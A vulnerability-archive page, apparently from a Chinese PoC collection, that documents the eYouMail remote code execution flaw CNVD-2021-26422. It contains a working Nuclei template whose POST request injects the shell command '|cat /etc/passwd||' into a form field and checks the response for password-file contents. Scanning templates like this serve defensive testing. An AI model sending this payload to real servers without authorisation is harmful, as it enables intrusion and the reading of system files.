---
title: 'CNVD-2021-26422: eYouMail - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: eYouMail
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-26422.yaml
biupoc_url: https://poc.biu.life/ti/larT_248pplgVmZxgqiWjA6nnj4ZA7W46r58xSHlGspWYxsvfZphReh3jekdRrIR4S09q38BgW0m29tsXaPlq0IfEK4DY9EZGA
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-26422
- https://github.com/Henry4E36/eyouRCE
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/CNVD-2021-26422.yaml
- https://s4e.io/tools/eyoumail-remote-code-execution-cnvd-2021-26422
- https://beaglesecurity.com/blog/vulnerability/eYou-e-mail-system-rce.html
- https://cloud.tencent.com/developer/article/2070001
- https://www.secrss.com/articles/30426
- https://github.com/MY0723/goby-poc/blob/goby-poc/Eyou_Mail_System_RCE_CNVD_2021_26422.json
- https://thehackernews.com/2024/11/androxgh0st-malware-integrates-mozi.html
- https://www.cloudsek.com/blog/mozi-resurfaces-as-androxgh0st-botnet-unraveling-the-latest-exploitation-wave
---

# CNVD-2021-26422: eYouMail - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/larT_248pplgVmZxgqiWjA6nnj4ZA7W46r58xSHlGspWYxsvfZphReh3jekdRrIR4S09q38BgW0m29tsXaPlq0IfEK4DY9EZGA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：eYouMail
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

eYouMail is susceptible to a remote code execution vulnerability.

## PoC

```yaml
id: CNVD-2021-26422

info:
  name: eYouMail - Remote Code Execution
  author: daffainfo
  severity: critical
  description: eYouMail is susceptible to a remote code execution vulnerability.
  reference:
    - https://github.com/ltfafei/my_POC/blob/master/CNVD-2021-26422_eYouMail/CNVD-2021-26422_eYouMail_RCE_POC.py
    - https://github.com/EdgeSecurityTeam/Vulnerability/blob/main/%E4%BA%BF%E9%82%AE%E9%82%AE%E4%BB%B6%E7%B3%BB%E7%BB%9F%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20(CNVD-2021-26422).md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: cnvd2021,cnvd,eyoumail,rce,vuln

http:
  - raw:
      - |
        POST /webadm/?q=moni_detail.do&action=gragh HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        type='|cat /etc/passwd||'

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100905490c927869af4b7cf56c5f6ebe64fc8d641c1097257e827dae90a87aaf3f002203f406db473a5e8f7117d1b5b118d8d11e31de43d58266ec02b223e6ffe99a798:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-26422-eyoumail-remote-code-execution.yaml`](../../pocs/2025/2025_cnvd-2021-26422-eyoumail-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-26422.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-26422
- https://github.com/Henry4E36/eyouRCE
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/CNVD-2021-26422.yaml
- https://s4e.io/tools/eyoumail-remote-code-execution-cnvd-2021-26422
- https://beaglesecurity.com/blog/vulnerability/eYou-e-mail-system-rce.html
- https://cloud.tencent.com/developer/article/2070001
- https://www.secrss.com/articles/30426
- https://github.com/MY0723/goby-poc/blob/goby-poc/Eyou_Mail_System_RCE_CNVD_2021_26422.json
- https://thehackernews.com/2024/11/androxgh0st-malware-integrates-mozi.html
- https://www.cloudsek.com/blog/mozi-resurfaces-as-androxgh0st-botnet-unraveling-the-latest-exploitation-wave
